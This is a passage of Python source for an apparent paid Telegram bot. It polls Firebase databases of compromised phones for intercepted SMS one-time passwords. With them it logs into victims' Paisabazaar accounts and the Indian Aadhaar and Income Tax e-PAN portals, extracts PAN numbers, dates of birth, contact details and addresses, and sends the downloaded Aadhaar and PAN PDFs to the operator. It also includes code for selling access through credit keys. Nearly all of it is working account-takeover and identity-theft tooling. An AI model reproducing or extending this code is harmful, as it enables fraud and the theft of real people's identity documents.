                res.__INITIAL_STATE__ = window.__INITIAL_STATE__ || null;
                return res;
            """)
            if captured:
                found = find_customer_profile(captured)
                if found:
                    profile = found
                    break
        except Exception:
            pass

        try:
            local_data = driver.execute_script("""
                var result = {};
                for (var i = 0; i < localStorage.length; i++) {
                    var k = localStorage.key(i);
                    try { result[k] = JSON.parse(localStorage.getItem(k)); }
                    catch(e) { result[k] = localStorage.getItem(k); }
                }
                return result;
            """)
            found = find_customer_profile(local_data)
            if found:
                profile = found
                break
        except Exception:
            pass
        time.sleep(1)

    if not profile:
        try:
            import gzip as _gzip
            import urllib.request as _urlreq
            cookies = {c['name']: c['value'] for c in driver.get_cookies()}
            cookie_header = "; ".join([f"{k}={v}" for k, v in cookies.items()])

            pb_access_token = cookies.get("pb-access-token", "") or driver.execute_script("return localStorage.getItem('pb-access-token') || localStorage.getItem('ssoToken') || '';")
            pb_pass_token = cookies.get("pb-pass-token", "") or cookies.get("PB_GLSS_TOKEN", "") or driver.execute_script("return localStorage.getItem('pb-pass-token') || '';")
            visit_id = cookies.get("visitId", "") or driver.execute_script("return localStorage.getItem('visitId') || '';")

            req_headers = {
                "Accept": "application/json, text/plain, */*",
                "Content-Type": "application/json",
                "User-Agent": driver.execute_script("return navigator.userAgent;"),
                "Origin": "https://creditreport.paisabazaar.com",
                "Referer": "https://creditreport.paisabazaar.com/",
                "non-app": "true",
                "site-origin": "BUREAU_WEB_MOBILE",
                "Cookie": cookie_header
            }
            if pb_access_token:
                req_headers["pb-access-token"] = pb_access_token
            if pb_pass_token:
                req_headers["pb-pass-token"] = pb_pass_token
            if visit_id:
                req_headers["visitid"] = visit_id

            target_url = "https://api2.paisabazaar.com/BSP/api/v1/customer/creditReport/overview"
            req = _urlreq.Request(target_url, headers=req_headers, method="GET")

            with _urlreq.urlopen(req, timeout=10) as response:
                resp_bytes = response.read()
                try:
                    resp_text = _gzip.decompress(resp_bytes).decode("utf-8")
                except Exception:
                    resp_text = resp_bytes.decode("utf-8")

                parsed = json.loads(resp_text)
                found = find_customer_profile(parsed)
                if found:
                    profile = found
        except Exception as e:
            logger.debug(f"Direct Python request fallback note: {e}")

    if profile:
        ordered_result = {
            "firstName": profile.get("firstName", ""),
            "lastName": profile.get("lastName", ""),
            "dob": profile.get("dob", ""),
            "emailId": profile.get("emailId", ""),
            "mobileNumber": profile.get("mobileNumber", ""),
            "panCard": profile.get("panCard", ""),
            "addressLine1": profile.get("addressLine1", "")
        }
        return True, ordered_result
    return False, "Customer profile data not found."

def find_customer_profile(obj):
    if isinstance(obj, str):
        try:
            parsed = json.loads(obj)
            return find_customer_profile(parsed)
        except Exception:
            return None
    if isinstance(obj, dict):
        if "customerProfile" in obj and isinstance(obj["customerProfile"], dict):
            return obj["customerProfile"]
        if "mobileNumber" in obj and "panCard" in obj:
            return obj
        for _, v in obj.items():
            res = find_customer_profile(v)
            if res: return res
    elif isinstance(obj, list):
        for item in obj:
            res = find_customer_profile(item)
            if res: return res
    return None

# ============== E-PORTAL BASE HELPERS ==============
def _epan_base_headers():
    return {
        "Host": "eportal.incometax.gov.in",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
        "Origin": "https://eportal.incometax.gov.in",
        "Referer": EPAN_HOME_URL,
    }

def _close_epan_session(sess):
    if sess is not None:
        try:
            sess.close()
        except Exception:
            pass

def _extract_epan_error_message(payload, fallback="Request failed"):
    if isinstance(payload, list) and payload:
        first = payload[0]
        if isinstance(first, dict):
            return first.get("desc") or first.get("message") or first.get("code") or fallback
    elif isinstance(payload, dict):
        errors = payload.get("errors") or []
        if errors and isinstance(errors, list) and isinstance(errors[0], dict):
            return errors[0].get("desc") or errors[0].get("message") or errors[0].get("code") or fallback
        messages = payload.get("messages") or []
        if messages and isinstance(messages, list) and isinstance(messages[0], dict):
            return messages[0].get("desc") or messages[0].get("message") or messages[0].get("code") or fallback
        return payload.get("desc") or payload.get("message") or payload.get("error") or fallback
    return fallback

def _new_epan_session():
    sess = curl_requests.Session(impersonate="chrome")
    try:
        sess.get(
            EPAN_HOME_URL,
            headers={
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                "Accept-Language": "en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7",
            },
            timeout=15,
        )
    except Exception as e:
        logger.debug(f"EPAN session bootstrap note: {e}")
    return sess

def download_epan_pdf_with_session(sess, ack_num: str, id_digits: str, pan: str = ""):
    pid = str(random.randint(1, 1000))
    enc_headers = _epan_base_headers()
    enc_headers["caller"] = "FO"

    enc_resp = sess.get(f"{EPAN_ENC_BASE_URL}/{pid}", headers=enc_headers, timeout=15)
    if enc_resp.status_code != 200:
        return False, f"enc HTTP {enc_resp.status_code}"

    try:
        enc_data = enc_resp.json() if enc_resp.content else {}
    except Exception:
        enc_data = {}
    pcode = str((enc_data or {}).get("encryptedValue") or "").strip()
    if not pcode:
        return False, "Missing pcode"

    pdf_headers = dict(enc_headers)
    pdf_headers["pid"] = pid
    pdf_headers["pcode"] = pcode
    pdf_headers["Content-Type"] = "application/json"

    pdf_resp = sess.post(
        EPAN_PDF_URL,
        headers=pdf_headers,
        json={"id": ack_num, "aadhaarNum": id_digits},
        timeout=25,
    )

    ctype = (pdf_resp.headers.get("Content-Type") or "").lower()
    is_pdf = "application/pdf" in ctype or pdf_resp.content.startswith(b"%PDF")
    if pdf_resp.status_code == 200 and is_pdf:
        cdisp = pdf_resp.headers.get("Content-Disposition") or ""
        m = re.search(r'filename="?([^";]+)"?', cdisp, re.IGNORECASE)
        filename = m.group(1).strip() if m else f"{pan or ack_num or 'epan_card'}.pdf"
        return True, (filename, pdf_resp.content)

    snippet = (pdf_resp.text or "").strip().replace("\n", " ")[:36]
    return False, f"HTTP {pdf_resp.status_code} {snippet}".strip()

# ============== E-PORTAL MULTI-OTP ENGINE (CORRECTED) ==============
def epan_request_aadhaar_otp(aadhaar_digits: str):
    digits = re.sub(r"\D", "", aadhaar_digits or "")
    if len(digits) != 12:
        return False, "Invalid 12-digit Aadhaar number."
    sess = None
    try:
        sess = _new_epan_session()
        api_headers = _epan_base_headers()
        api_headers["Content-Type"] = "application/json"
        check_payload = {
            "serviceName": "ePanDetlService",
            "aadhaarNum": digits,
            "uidaiDetailsFlag": "N",
            "viewPanStatusFlag": "Y",
        }
        check_resp = sess.post(EPAN_GET_ENTITY_URL, headers=api_headers, json=check_payload, timeout=15)
        if check_resp.status_code != 200:
            _close_epan_session(sess)
            return False, f"Portal check failed (HTTP {check_resp.status_code})."
        try:
            check_data = check_resp.json()
        except Exception:
            check_data = None
        if isinstance(check_data, list) and check_data:
            code = str(check_data[0].get("code") or "").strip()
            if code and code != "EF00000":
                _close_epan_session(sess)
                return False, _extract_epan_error_message(check_data, f"Portal returned {code}")
        otp_payload = {
            "serviceName": "ePanDetlService",
            "aadhaarNum": digits,
            "uidaiDetailsFlag": "N",
            "viewPanStatusFlag": "Y",
            "emailValidationReq": "N",
        }
        otp_resp = sess.post(EPAN_VALIDATE_OTP_URL, headers=api_headers, json=otp_payload, timeout=20)
        if otp_resp.status_code != 200:
            _close_epan_session(sess)
            return False, f"Failed to send Aadhaar OTP (HTTP {otp_resp.status_code})."
        try:
            otp_data = otp_resp.json()
        except Exception:
            otp_data = {}
        msgs = otp_data.get("messages") or []
        msg_code = str(msgs[0].get("code") or "") if msgs and isinstance(msgs[0], dict) else ""
        if msg_code and msg_code != "EF00000":
            _close_epan_session(sess)
            return False, _extract_epan_error_message(otp_data, f"OTP error ({msg_code})")
        txn_no = str(otp_data.get("txnNo") or "").strip()
        if not txn_no:
            _close_epan_session(sess)
            return False, _extract_epan_error_message(otp_data, "Portal did not return txnNo for OTP.")
        return True, {"session": sess, "txn_no": txn_no, "aadhaar": digits}
    except Exception as e:
        _close_epan_session(sess)
        return False, f"Aadhaar OTP request failed — {e}"

def epan_verify_aadhaar_otp(sess, aadhaar: str, txn_no: str, otp: str):
    otp_clean = re.sub(r"\D", "", otp or "")
    if len(otp_clean) < 4 or len(otp_clean) > 8:
        return False, "Invalid Aadhaar OTP."
    if sess is None or not txn_no:
        return False, "Aadhaar OTP session expired."
    try:
        api_headers = _epan_base_headers()
        api_headers["Content-Type"] = "application/json"
        verify_payload = {
            "serviceName": "ePanDetlService",
            "aadhaarNum": aadhaar,
            "uidaiDetailsFlag": "Y",
            "viewPanStatusFlag": "Y",
            "otp": otp_clean,
            "txnNo": txn_no,
        }
        verify_resp = sess.post(EPAN_GET_ENTITY_URL, headers=api_headers, json=verify_payload, timeout=20)
        if verify_resp.status_code != 200:
            return False, f"Aadhaar OTP verification failed (HTTP {verify_resp.status_code})."
        try:
            data = verify_resp.json()
        except Exception:
            return False, "Invalid response while verifying Aadhaar OTP."
        if isinstance(data, list):
            return False, _extract_epan_error_message(data, "Aadhaar OTP verification failed.")
        errors = data.get("errors") or []
        msgs = data.get("messages") or []
        msg_code = str(msgs[0].get("code") or "") if msgs and isinstance(msgs[0], dict) else ""
        if errors or (msg_code and msg_code != "EF00000"):
            return False, _extract_epan_error_message(data, "Invalid or expired Aadhaar OTP.")
        ack_num = str(data.get("ackNum") or "").strip()
        if not ack_num:
            return False, _extract_epan_error_message(data, "Acknowledgement number not returned by portal.")
        aadhaar_pdf_b64 = data.get("aadhaarPdf") or data.get("eAadhaarPdf") or data.get("pdfBase64")
        return True, {
            "ack_num": ack_num,
            "pan": str(data.get("pan") or "").strip(),
            "name": str(data.get("aadhaarName") or "").strip(),
            "dob": str(data.get("aadhaarBirthDt") or "").strip(),
            "aadhaar_pdf_b64": aadhaar_pdf_b64 if isinstance(aadhaar_pdf_b64, str) else None,
            "is_pdf_generated": str(data.get("isPdfGenerated") or "").strip().upper(),
            "remarks": str(data.get("remarksTxt") or "").strip(),
        }
    except Exception as e:
        return False, f"Aadhaar OTP verification error — {e}"

def epan_request_adhar_document_otp(sess, aadhaar: str, ack_num: str):
    try:
        api_headers = _epan_base_headers()
        api_headers["Content-Type"] = "application/json"
        payload = {
            "serviceName": "ePanDocService",
            "aadhaarNum": aadhaar,
            "ackNum": ack_num,
            "uidaiDetailsFlag": "N",
            "emailValidationReq": "N",
        }
        resp = sess.post(EPAN_VALIDATE_OTP_URL, headers=api_headers, json=payload, timeout=20)
        if resp.status_code != 200:
            return False, f"Adhar doc OTP request failed (HTTP {resp.status_code})."
        try:
            data = resp.json()
        except Exception:
            data = {}
        msgs = data.get("messages") or []
        msg_code = str(msgs[0].get("code") or "") if msgs and isinstance(msgs[0], dict) else ""
        if msg_code and msg_code != "EF00000":
            return False, _extract_epan_error_message(data, f"Adhar doc OTP error ({msg_code})")
        txn_no_doc = str(data.get("txnNo") or "").strip()
        if not txn_no_doc:
            return False, _extract_epan_error_message(data, "Portal did not return txnNo for Adhar doc OTP.")
        return True, {"txn_no_doc": txn_no_doc}
    except Exception as e:
        return False, f"Adhar doc OTP request error — {e}"

def epan_download_pdf_with_adhar_otp(sess, aadhaar: str, ack_num: str, txn_no_doc: str, otp_doc: str, pan: str = ""):
    otp_clean = re.sub(r"\D", "", otp_doc or "")
    if len(otp_clean) < 4:
        return False, "Invalid Adhar document OTP."
    try:
        api_headers = _epan_base_headers()
        api_headers["Content-Type"] = "application/json"
        verify_payload = {
            "serviceName": "ePanDocService",
            "aadhaarNum": aadhaar,
            "ackNum": ack_num,
            "uidaiDetailsFlag": "Y",
            "otp": otp_clean,
            "txnNo": txn_no_doc,
        }
        verify_resp = sess.post(EPAN_GET_ENTITY_URL, headers=api_headers, json=verify_payload, timeout=20)
        if verify_resp.status_code != 200:
            return False, f"Adhar doc OTP verify failed (HTTP {verify_resp.status_code})."
        try:
            data = verify_resp.json()
        except Exception:
            return False, "Invalid response while verifying Adhar doc OTP."
        errors = data.get("errors") if isinstance(data, dict) else None
        msgs = data.get("messages") if isinstance(data, dict) else None
        msg_code = str(msgs[0].get("code") or "") if msgs and isinstance(msgs[0], dict) else ""
        if errors or (msg_code and msg_code != "EF00000"):
            return False, _extract_epan_error_message(data, "Invalid or expired Adhar doc OTP.")
    except Exception as e:
        return False, f"Adhar doc OTP verification error — {e}"
    return download_epan_pdf_with_session(sess, ack_num, aadhaar, pan=pan)

# ============== FIREBASE BATCH WORKFLOW ==============
def _format_two_col_board(panel_name: str, done_count: int, total_count: int, ok_count: int, fail_count: int, row_pairs: list):
    col1_w = 24
    header = f"{'DEVICE / MOBILE':<{col1_w}} | {'STATUS'}"
    sep = "-" * (col1_w + 34)
    if row_pairs:
        lines = []
        for left_txt, right_txt in row_pairs:
            c1 = html.escape(left_txt[:col1_w]).ljust(col1_w)
            lines.append(f"{c1} | {html.escape(right_txt)}")
        table_body = "\n".join(lines)
    else:
        table_body = "Scanning available devices... | ⏳ Running"

    return (
        f"⚡ <b>FIREBASE AUTO BATCH DOWNLOAD</b>\n\n"
        f"💎 <b>Panel:</b> <code>{html.escape(panel_name)}</code>\n"
        f"📊 <b>Progress:</b> {done_count}/{total_count} (🟢 {ok_count} | 🔴 {fail_count})\n\n"
        f"<pre>{header}\n{sep}\n{table_body}</pre>"
    )

def run_firebase_batch_workflow(chat_id: int, status_mid: int, mode: str, fb_urls: list):
    async def _runner():
        processed_cids = set()
        batch_num = 0
        total_devices_processed = 0
        total_pdfs_sent = 0
        all_pairs = []
        ok_total = 0
        fail_total = 0
        last_panel = "firebase"
        board_lock = asyncio.Lock()

        otp_session = await _get_fb_session()

        try:
            while True:
                cur_sess = get_session(chat_id)
                if cur_sess.get("step") != "running_firebase_batch":
                    break
                batch_devices = await collect_next_firebase_batch(fb_urls, processed_cids=processed_cids, max_devices=MAX_BATCH_DEVICES)
                if not batch_devices:
                    break
                batch_num += 1
                last_panel = batch_devices[0]["panel"]
                batch_start_idx = total_devices_processed + 1
                batch_total_planned = batch_start_idx + len(batch_devices) - 1
                done_in_batch = 0

                async def _refresh_board():
                    async with board_lock:
                        cur_done = total_devices_processed + done_in_batch
                        edit_message(chat_id, status_mid, _format_two_col_board(last_panel, cur_done, batch_total_planned, ok_total, fail_total, all_pairs))

                await _refresh_board()

                async def _handle_one_device(pos: int, dev: dict):
                    nonlocal total_pdfs_sent, ok_total, fail_total, done_in_batch
                    global_idx = batch_start_idx + pos - 1
                    cid = dev["cid"]
                    phones = dev["phones"]
                    suffix_id = phones[0][-4:] if phones else cid[-4:]
                    tag = dev.get("tag") or f"@{cid[:8].upper()}"
                    col_left = f"[{global_idx:02d}] …{suffix_id} ({tag})"
                    known_keys = set(dev.get("known_keys") or ())

                    async def _append_ok(status_str):
                        nonlocal ok_total, done_in_batch
                        async with board_lock:
                            ok_total += 1
                            all_pairs.append((col_left, status_str))
                            done_in_batch += 1
                        await _refresh_board()

                    async def _append_fail(err_str):
                        nonlocal fail_total, done_in_batch
                        async with board_lock:
                            fail_total += 1
                            all_pairs.append((col_left, f"❌ {err_str}"))
                            done_in_batch += 1
                        await _refresh_board()

                    # ---------- fb_to_pan_details: 1 OTP via Paisabazaar Selenium ----------
                    if mode == "fb_to_pan_details":
                        phone = phones[0] if phones else ""
                        if not phone:
                            await _append_fail("No phone in messages for Paisabazaar")
                            return
                        known_keys = await _snapshot_known_keys(otp_session, dev["firebase_url"], cid)
                        driver = await asyncio.to_thread(get_driver)
                        try:
                            ok_send, msg_send = await asyncio.to_thread(initiate_paisabazaar_login, driver, phone)
                            if not ok_send:
                                await _append_fail(f"PB: {msg_send}")
                                return
                            otp1 = await wait_for_device_otp_30s(
                                otp_session, dev["firebase_url"], cid,
                                known_keys=known_keys, timeout_sec=OTP_TIMEOUT,
                            )
                            if not otp1:
                                try:
                                    async with otp_session.get(f'{dev["firebase_url"]}messages/{cid}.json?shallow=true', timeout=5) as r:
                                        k_now = await r.json(content_type=None)
                                        n_now = len(k_now) if isinstance(k_now, dict) else 0
                                except Exception:
                                    n_now = -1
                                await _append_fail(f"PB OTP timeout (msgs now={n_now}, before={len(known_keys)})")
                                return
                            success, result = await asyncio.to_thread(submit_paisabazaar_otp_and_extract, driver, otp1)
                            if not success:
                                await _append_fail(f"PB extract: {str(result)[:40]}")
                                return
                            pan = result.get("panCard", "") or "N/A"
                            name = f"{result.get('firstName','')} {result.get('lastName','')}".strip() or "N/A"
                            await _append_ok(f"🟢 PAN {pan} ({name})")
                        finally:
                            try:
                                driver.quit()
                            except Exception:
                                pass
                        return

                    # ---------- fb_to_adhar: phone-driven, 2 OTPs, 30s each ----------
                    if mode == "fb_to_adhar":
                        registered_mobile = phones[0] if phones else ""
                        if not registered_mobile:
                            await _append_fail("No phone in Firebase messages")
                            return

                        holder_name, holder_dob = _extract_name_dob_from_device(dev)
                        if holder_name and holder_name.strip().lower() in ("mr", "mrs"):
                            if holder_name.strip().lower() == "mr":
                                name_candidates = ["Mr", "Mr.", "Shri", "Sh.", "Kumar"]
                            else:
                                name_candidates = ["Mrs", "Mrs.", "Ms", "Ms.", "Smt", "Smt.", "Miss", "Kumari"]
                        elif holder_name:
                            name_candidates = [holder_name]
                        else:
                            name_candidates = [
                                "Mr", "Mr.", "Shri", "Sh.", "Kumar",
                                "Mrs", "Mrs.", "Ms", "Ms.", "Smt", "Smt.", "Miss", "Kumari",
                            ]

                        p1_ok, p1_res = await asyncio.to_thread(
                            uidai_retrieve_otp_request, name_candidates, holder_dob, registered_mobile
                        )
                        if not p1_ok:
                            await _append_fail(f"Retrieve OTP send: {p1_res}")
                            return

                        otp1 = await wait_for_device_otp_30s(
                            otp_session, dev["firebase_url"], cid,
                            known_keys=known_keys, timeout_sec=OTP_TIMEOUT,
                        )
                        if not otp1:
                            await _append_fail("OTP #1 (Retrieve EID) timeout")
                            return
                        known_keys = await _snapshot_known_keys(otp_session, dev["firebase_url"], cid)

                        v1_ok, v1_res = await asyncio.to_thread(uidai_retrieve_otp_verify, p1_res, otp1)
                        if not v1_ok:
                            await _append_fail(f"EID verify: {v1_res}")
                            return

                        eid = v1_res["eid"]
                        final_uid = v1_res.get("uid") or eid
                        final_name = v1_res.get("name") or p1_res.get("name_used") or "N/A"

                        p2_ok, p2_res = await asyncio.to_thread(uidai_download_otp_request, eid)
                        if not p2_ok:
                            await _append_fail(f"Download OTP send: {p2_res}")
                            return

                        otp2 = await wait_for_device_otp_30s(
                            otp_session, dev["firebase_url"], cid,
                            known_keys=known_keys, timeout_sec=OTP_TIMEOUT,
                        )
                        if not otp2:
                            await _append_fail("OTP #2 (Aadhaar download) timeout")
                            return

                        d_ok, d_res = await asyncio.to_thread(uidai_download_otp_verify, p2_res, otp2)
                        if not d_ok:
                            await _append_fail(f"Aadhaar download: {d_res}")
                            return

                        fname, pdf_bytes = d_res
                        send_document(
                            chat_id, pdf_bytes, filename=fname,
                            caption=(
                                f"🪪 <b>Aadhaar PDF</b> — <code>{html.escape(fname)}</code>\n"
                                f"◆ <b>Name:</b> <code>{html.escape(final_name)}</code>\n"
                                f"◆ <b>Mobile:</b> <code>{html.escape(registered_mobile)}</code>\n"
                                f"◆ <b>EID:</b> <code>{html.escape(eid)}</code>\n"
                                f"◆ <b>Aadhaar:</b> <code>{html.escape(final_uid)}</code>\n"
                                f"<i>Batch #{batch_num}, Device: {html.escape(cid[:12])}</i>"
                            ),
                        )
                        total_pdfs_sent += 1
                        await _append_ok(f"🟢 Aadhaar PDF ({final_name})")
                        return

                    # ---------- fb_to_pan_pdfs / fb_to_adhar_pan_pdfs: 3 OTPs via e-Portal ----------
                    aadhaar_digits = ""
                    for cand in dev.get("twelve_digit_ids") or []:
                        aadhaar_digits = cand
                        break
                    if not aadhaar_digits:
                        await _append_fail("No 12-digit Aadhaar in messages")
                        return

                    a_ok, a_res = await asyncio.to_thread(epan_request_aadhaar_otp, aadhaar_digits)
                    if not a_ok:
                        await _append_fail(f"Aadhaar OTP send: {a_res}")
                        return

                    otp1 = await wait_for_device_otp_30s(otp_session, dev["firebase_url"], cid, known_keys=known_keys, timeout_sec=OTP_TIMEOUT)
                    if not otp1:
                        _close_epan_session(a_res["session"])
                        await _append_fail("OTP #1 (Aadhaar) timeout")
                        return
                    known_keys = await _snapshot_known_keys(otp_session, dev["firebase_url"], cid)

                    b_ok, b_res = await asyncio.to_thread(
                        epan_verify_aadhaar_otp,
                        a_res["session"], a_res["aadhaar"], a_res["txn_no"], otp1,
                    )
                    if not b_ok:
                        _close_epan_session(a_res["session"])
                        await _append_fail(f"Aadhaar OTP verify: {b_res}")
                        return
                    ack_num = b_res["ack_num"]
                    pan_no = b_res.get("pan") or ""
                    holder = b_res.get("name") or ""
                    aadhaar_pdf_b64 = b_res.get("aadhaar_pdf_b64")

                    c_ok, c_res = await asyncio.to_thread(epan_request_adhar_document_otp, a_res["session"], aadhaar_digits, ack_num)
                    if not c_ok:
                        _close_epan_session(a_res["session"])
                        await _append_fail(f"Adhar doc OTP send: {c_res}")
                        return
                    otp2 = await wait_for_device_otp_30s(otp_session, dev["firebase_url"], cid, known_keys=known_keys, timeout_sec=OTP_TIMEOUT)
                    if not otp2:
                        _close_epan_session(a_res["session"])
                        await _append_fail("OTP #2 (Adhar doc details) timeout")
                        return
                    known_keys = await _snapshot_known_keys(otp_session, dev["firebase_url"], cid)

                    c2_ok, c2_res = await asyncio.to_thread(epan_request_adhar_document_otp, a_res["session"], aadhaar_digits, ack_num)
                    if not c2_ok:
                        _close_epan_session(a_res["session"])
                        await _append_fail(f"PDF OTP send: {c2_res}")
                        return
                    otp3 = await wait_for_device_otp_30s(otp_session, dev["firebase_url"], cid, known_keys=known_keys, timeout_sec=OTP_TIMEOUT)
                    if not otp3:
                        _close_epan_session(a_res["session"])
                        await _append_fail("OTP #3 (PDF download) timeout")
                        return

                    d_ok, d_res = await asyncio.to_thread(
                        epan_download_pdf_with_adhar_otp,
                        a_res["session"], aadhaar_digits, ack_num, c2_res["txn_no_doc"], otp3, pan=pan_no,
                    )

                    if not d_ok:
                        c3_ok, c3_res = await asyncio.to_thread(epan_request_adhar_document_otp, a_res["session"], aadhaar_digits, ack_num)
                        if c3_ok:
                            known_keys = await _snapshot_known_keys(otp_session, dev["firebase_url"], cid)
                            otp3b = await wait_for_device_otp_30s(otp_session, dev["firebase_url"], cid, known_keys=known_keys, timeout_sec=OTP_TIMEOUT)
                            if otp3b:
                                d_ok, d_res = await asyncio.to_thread(
                                    epan_download_pdf_with_adhar_otp,
                                    a_res["session"], aadhaar_digits, ack_num, c3_res["txn_no_doc"], otp3b, pan=pan_no,
                                )
                    _close_epan_session(a_res["session"])

                    if not d_ok:
                        await _append_fail(f"PDF: {d_res}")
                        return

                    pan_fname, pan_bytes = d_res
                    send_document(chat_id, pan_bytes, filename=pan_fname,
                                  caption=f"📄 <b>PAN PDF</b> — <code>{html.escape(pan_fname)}</code> (Batch #{batch_num}, Device: <code>{html.escape(cid[:12])}</code>)")
                    total_pdfs_sent += 1

                    if mode == "fb_to_adhar_pan_pdfs":
                        if aadhaar_pdf_b64:
                            try:
                                raw = re.sub(r"^data:application/pdf;base64,", "", aadhaar_pdf_b64.strip())
                                adhar_bytes = base64.b64decode(raw)
                                if adhar_bytes.startswith(b"%PDF"):
                                    afname = f"adhar_{aadhaar_digits[-4:]}.pdf"
                                    send_document(chat_id, adhar_bytes, filename=afname,
                                                  caption=f"🪪 <b>Adhar PDF</b> — <code>{html.escape(afname)}</code> (Batch #{batch_num}, Device: <code>{html.escape(cid[:12])}</code>)")
                                    total_pdfs_sent += 1
                                    await _append_ok(f"🟢 Done ({holder or pan_no} + PDFs)")
                                    return
                            except Exception:
                                pass
                        await _append_ok(f"🟢 Done ({holder or pan_no} + PAN PDF)")
                        return

                    await _append_ok(f"🟢 Done ({holder or pan_no})")
                    return

                await asyncio.gather(
                    *(_handle_one_device(i, d_item) for i, d_item in enumerate(batch_devices, start=1))
                )
                total_devices_processed += len(batch_devices)
        finally:
            await otp_session.close()

        if total_pdfs_sent > 0:
            deduct_credit(chat_id)

        if total_devices_processed == 0:
            edit_message(
                chat_id,
                status_mid,
                f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>No online devices found in configured Firebase DBs.</b>",
                reply_markup=get_main_keyboard(chat_id),
            )
            return

        final_board = _format_two_col_board(
            last_panel,
            total_devices_processed,
            total_devices_processed,
            ok_total,
            fail_total,
            all_pairs,
        )
        if len(final_board) > 3950:
            final_board = final_board[:3950] + "\n<i>...truncated</i>"

        edit_message(
            chat_id,
            status_mid,
            final_board,
            reply_markup=get_main_keyboard(chat_id),
        )

    try:
        asyncio.run(_runner())
    except Exception as e:
        edit_message(
            chat_id,
            status_mid,
            f"<b>{BOT_NAME}</b>\n{DIVIDER}\n❌ <b>Batch Error:</b> {html.escape(str(e))}",
            reply_markup=get_main_keyboard(chat_id),
        )
    finally:
        clear_session(chat_id)

# ============== ADHAR TO PAN PDF (DIRECT FOS+12DIGIT) ==============
def process_adhar_to_pan_pdf(input_value: str):
    raw = (input_value or "").strip()
    ack_match = re.search(r"\b(FOS[A-Z0-9]+)\b", raw, re.IGNORECASE)
    id_match = re.search(r"\b(\d{12})\b", re.sub(r"\s+", " ", raw))
    if not ack_match or not id_match:
        return False, "Both Acknowledgement Number (FOS...) and 12-digit number are required."
    ack_num = ack_match.group(1).upper()
    digits = id_match.group(1)
    sess = None
    try:
        sess = _new_epan_session()
        return download_epan_pdf_with_session(sess, ack_num, digits)
    except Exception as e:
        return False, f"PDF Download Failed — {e}"
    finally:
        _close_epan_session(sess)

# ============== MESSAGE HANDLER ENGINE ==============
def handle_message(chat_id, msg):
    message_text = msg.get('text', msg.get('caption', '')).strip()
    s = get_session(chat_id)
    current_step = s.get('step', 'main')
    d = s.get('data', {})

    _from = msg.get('from', {})
    referrer_id = d.get('referrer_id')
    ensure_user(
        chat_id,
        referrer_id=referrer_id,
        first_name=_from.get('first_name'),
        last_name=_from.get('last_name'),
        username=_from.get('username')
    )
    check_and_notify_expiry(chat_id)

    tag = get_user_log_tag(chat_id)
    logger.info(f"{tag} Msg: '{message_text[:60]}' | Step: {current_step}")

    if chat_id not in OWNER_IDS:
        u = get_user(chat_id)
        if u and u.get('banned'):
            send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 🚫 access revoked ]</b>\n\nYour access has been revoked.")
            return

    if chat_id in OWNER_IDS and message_text.startswith('/'):
        if handle_owner_command(chat_id, message_text):
            return

    if chat_id in OWNER_IDS:
        if current_step == 'awaiting_key_credits':
            try:
                credits_val = int(message_text.strip())
                amount = d.get('key_amount', 1)
                keys_list = []
                for _ in range(amount):
                    key_code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))
                    keys_list.append(key_code)
                    keys_collection.insert_one({
                        "_id": key_code,
                        "credits": credits_val,
                        "used": False,
                        "created_by": chat_id,
                        "created_at": now_ist().isoformat()
                    })
                keys_str = "\n".join([f"<code>{k}</code>" for k in keys_list])
                clear_session(chat_id)
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ 🔢 limited keys generated ]</b>\n\n{keys_str}")
            except ValueError:
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Enter a valid number of credits.")
            return

        if current_step == 'awaiting_key_days':
            try:
                days_val = int(message_text.strip())
                amount = d.get('key_amount', 1)
                keys_list = []
                for _ in range(amount):
                    key_code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=16))
                    keys_list.append(key_code)
                    keys_collection.insert_one({
                        "_id": key_code,
                        "credits": -1,
                        "days": days_val,
                        "used": False,
                        "created_by": chat_id,
                        "created_at": now_ist().isoformat()
                    })
                keys_str = "\n".join([f"<code>{k}</code>" for k in keys_list])
                clear_session(chat_id)
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n<b>[ ♾️ unlimited keys generated ]</b>\n\n{keys_str}")
            except ValueError:
                send_message(chat_id, f"<b>{BOT_NAME}</b>\n{DIVIDER}\n✗  Enter a valid number of days.")
            return

        if current_step == 'awaiting_revoke_id':
            target_id_str = message_text.strip()
            if target_id_str.isdigit():
                u = users_col.find_one({"_id": target_id_str})
                if u:
                    users_col.update_one({"_id": target_id_str}, {"$set": {"credits": 0, "lifetime": False, "banned": True}})
                    clear_session(chat_id)
                    send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n<b>[ 🚫 access revoked ]</b>\n\n◆ ID — <code>{target_id_str}</code>")
                else:
                    send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n✗ User ID not found.")
            return

        if current_step == 'awaiting_search_user':
            query = message_text.strip()
            user_doc = get_user(query) if query.isdigit() else users_col.find_one({"username": {"$regex": f"^{query.lstrip('@')}$", "$options": "i"}})
            if user_doc:
                show_user_profile_admin(chat_id, user_doc.get('_id'))
                clear_session(chat_id)
            else:
                send_message(chat_id, f"{BOT_NAME}\n{DIVIDER}\n❌ User not found.")
            return

        if current_step == 'awaiting_edit_user_credits':
            target_uid = d.get('target_uid')
            msg_id = d.get('msg_id')
            try:
                amount = int(message_text.strip())
                user_doc = users_col.find_one({"_id": target_uid})
                if user_doc:
                    new_credits = max(0, user_doc.get('credits', 0) + amount)
                    users_col.update_one({"_id": target_uid}, {"$set": {"credits": new_credits}})
                    invalidate_cached_user(target_uid)
                    show_user_profile_admin(chat_id, target_uid, msg_id)
                    clear_session(chat_id)
            except ValueError:
                send_message(chat_id, "❌ Invalid number.")
            return

        if current_step == 'awaiting_edit_user_unlimited':
            target_uid = d.get('target_uid')
            msg_id = d.get('msg_id')
            val_str = message_text.strip()
            if val_str == "-0":
                users_col.update_one({"_id": target_uid}, {"$set": {"lifetime": False}, "$unset": {"expiry": ""}})
                invalidate_cached_user(target_uid)
                show_user_profile_admin(chat_id, target_uid, msg_id)
                clear_session(chat_id)
                return
            try:
